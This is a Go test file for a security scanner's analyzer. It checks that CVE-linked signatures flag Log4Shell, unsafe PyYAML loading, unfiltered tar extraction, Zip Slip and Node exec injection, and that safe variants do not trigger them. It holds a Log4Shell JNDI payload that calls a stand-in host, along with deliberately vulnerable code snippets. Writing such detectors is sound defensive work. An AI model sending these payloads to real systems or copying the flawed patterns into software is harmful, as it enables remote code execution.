package variants

import (
	"context"
	"os"
	"path/filepath"
	"testing"

	"github.com/nox-hq/nox/core/discovery"
)

func scan(t *testing.T, name, body string) []string {
	t.Helper()
	dir := t.TempDir()
	abs := filepath.Join(dir, name)
	if err := os.MkdirAll(filepath.Dir(abs), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(abs, []byte(body), 0o644); err != nil {
		t.Fatal(err)
	}
	art := discovery.Artifact{Path: name, AbsPath: abs, Type: discovery.Source}
	fs, err := NewAnalyzer().ScanArtifacts(context.Background(), []discovery.Artifact{art})
	if err != nil {
		t.Fatal(err)
	}
	var ids []string
	items := fs.Findings()
	for i := range items {
		ids = append(ids, items[i].RuleID)
	}
	return ids
}

func has(ids []string, id string) bool {
	for _, x := range ids {
		if x == id {
			return true
		}
	}
	return false
}

func TestSignaturesCompile(t *testing.T) {
	a := NewAnalyzer()
	if len(a.Signatures()) == 0 {
		t.Fatal("no signatures compiled")
	}
	for _, s := range a.Signatures() {
		if s.re == nil {
			t.Errorf("signature %s did not compile", s.ID)
		}
		if s.CVE == "" {
			t.Errorf("signature %s has no CVE", s.ID)
		}
	}
}

func TestLog4Shell(t *testing.T) {
	ids := scan(t, "Config.java", `logger.info("User-Agent: ${jndi:ldap://evil.example/a}");`)
	if !has(ids, "VARIANT-001") {
		t.Errorf("expected VARIANT-001 (Log4Shell); got %v", ids)
	}
}

func TestPyYAMLUnsafeVsSafe(t *testing.T) {
	unsafe := scan(t, "load.py", "import yaml\ndata = yaml.load(untrusted)\n")
	if !has(unsafe, "VARIANT-002") {
		t.Errorf("expected VARIANT-002 for yaml.load without Loader; got %v", unsafe)
	}
	safe := scan(t, "load.py", "import yaml\ndata = yaml.load(untrusted, Loader=yaml.SafeLoader)\n")
	if has(safe, "VARIANT-002") {
		t.Errorf("yaml.load with SafeLoader must not fire VARIANT-002; got %v", safe)
	}
	safe2 := scan(t, "load.py", "data = yaml.safe_load(untrusted)\n")
	if has(safe2, "VARIANT-002") {
		t.Errorf("yaml.safe_load must not fire VARIANT-002; got %v", safe2)
	}
}

func TestTarExtractAllFilter(t *testing.T) {
	unsafe := scan(t, "x.py", "tar.extractall(dest)\n")
	if !has(unsafe, "VARIANT-003") {
		t.Errorf("expected VARIANT-003 for extractall without filter; got %v", unsafe)
	}
	safe := scan(t, "x.py", "tar.extractall(dest, filter='data')\n")
	if has(safe, "VARIANT-003") {
		t.Errorf("extractall with filter must not fire; got %v", safe)
	}
}

func TestZipSlip(t *testing.T) {
	ids := scan(t, "Unzip.java", `File f = new File(destDir, entry.getName());`)
	if !has(ids, "VARIANT-004") {
		t.Errorf("expected VARIANT-004 (Zip Slip); got %v", ids)
	}
}

func TestNodeExecInjection(t *testing.T) {
	ids := scan(t, "run.ts", "exec(`ls ${userDir}`);")
	if !has(ids, "VARIANT-006") {
		t.Errorf("expected VARIANT-006 (exec injection); got %v", ids)
	}
	safe := scan(t, "run.ts", "execFile('ls', [userDir]);")
	if has(safe, "VARIANT-006") {
		t.Errorf("execFile with arg array must not fire; got %v", safe)
	}
}

func TestExtScoping(t *testing.T) {
	// The Python yaml signature must not fire on a JS file.
	ids := scan(t, "app.js", "yaml.load(x)\n")
	if has(ids, "VARIANT-002") {
		t.Errorf("python-scoped VARIANT-002 fired on .js; got %v", ids)
	}
}

// A Loader named by a bare identifier is resolved in the same file. pydantic-ai
// subclasses yaml.BaseLoader (strings only) and binds getattr(yaml,
// 'CSafeLoader', yaml.SafeLoader); both were reported as the full loader of
// CVE-2020-14343 (#928). A name bound to any unsafe loader, or defined
// nowhere in the file, still fires.
func TestPyYAMLLoaderResolvedInFile(t *testing.T) {
	safe := []struct{ name, src string }{
		{"BaseLoader subclass", "import yaml\n\nclass UniqueKeyLoader(yaml.BaseLoader):\n    pass\n\ndef parse(s):\n    return yaml.load(s, Loader=UniqueKeyLoader)\n"},
		{"getattr safe binding", "import yaml\n\ndef load(p):\n    loader = getattr(yaml, 'CSafeLoader', yaml.SafeLoader)\n    return yaml.load(p.read_text(), Loader=loader)\n"},
	}
	for _, c := range safe {
		if has(scan(t, "m.py", c.src), "VARIANT-002") {
			t.Errorf("%s: VARIANT-002 fired on a safe loader", c.name)
		}
	}
	unsafe := []struct{ name, src string }{
		{"FullLoader subclass", "import yaml\n\nclass L(yaml.FullLoader):\n    pass\n\nyaml.load(s, Loader=L)\n"},
		{"conditional unsafe", "import yaml\nloader = yaml.Loader if trusted else yaml.SafeLoader\nyaml.load(s, Loader=loader)\n"},
		{"mixed bases", "import yaml\n\nclass L(yaml.SafeLoader, yaml.UnsafeLoader):\n    pass\n\nyaml.load(s, Loader=L)\n"},
		{"rebound unsafe", "import yaml\nloader = yaml.SafeLoader\nloader = yaml.UnsafeLoader\nyaml.load(s, Loader=loader)\n"},
		{"imported, undefined", "import yaml\nfrom loaders import L\nyaml.load(s, Loader=L)\n"},
	}
	for _, c := range unsafe {
		if !has(scan(t, "m.py", c.src), "VARIANT-002") {
			t.Errorf("%s: VARIANT-002 no longer fires", c.name)
		}
	}
}

// A signature's CWE is its findings' and rule's "cwe" metadata, so a rule
// stating the same weakness at the same line (DESER-001 for VARIANT-002)
// yields to it; a signature without one carries no "cwe" key.
func TestSignatureCWEIsMetadata(t *testing.T) {
	dir := t.TempDir()
	abs := filepath.Join(dir, "load.py")
	if err := os.WriteFile(abs, []byte("import yaml\ndata = yaml.load(untrusted)\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	a := NewAnalyzer()
	fs, err := a.ScanArtifacts(context.Background(), []discovery.Artifact{{Path: "load.py", AbsPath: abs, Type: discovery.Source}})
	if err != nil {
		t.Fatal(err)
	}
	items := fs.Findings()
	if len(items) != 1 || items[0].Metadata["cwe"] != "CWE-502" {
		t.Fatalf("VARIANT-002 finding metadata: %+v", items)
	}
	for _, r := range a.Rules().Rules() {
		switch r.ID {
		case "VARIANT-002":
			if r.Metadata["cwe"] != "CWE-502" {
				t.Errorf("VARIANT-002 rule cwe = %q", r.Metadata["cwe"])
			}
		case "VARIANT-001":
			if _, ok := r.Metadata["cwe"]; ok {
				t.Errorf("VARIANT-001 has no CWE in its signature, got %q", r.Metadata["cwe"])
			}
		}
	}
}
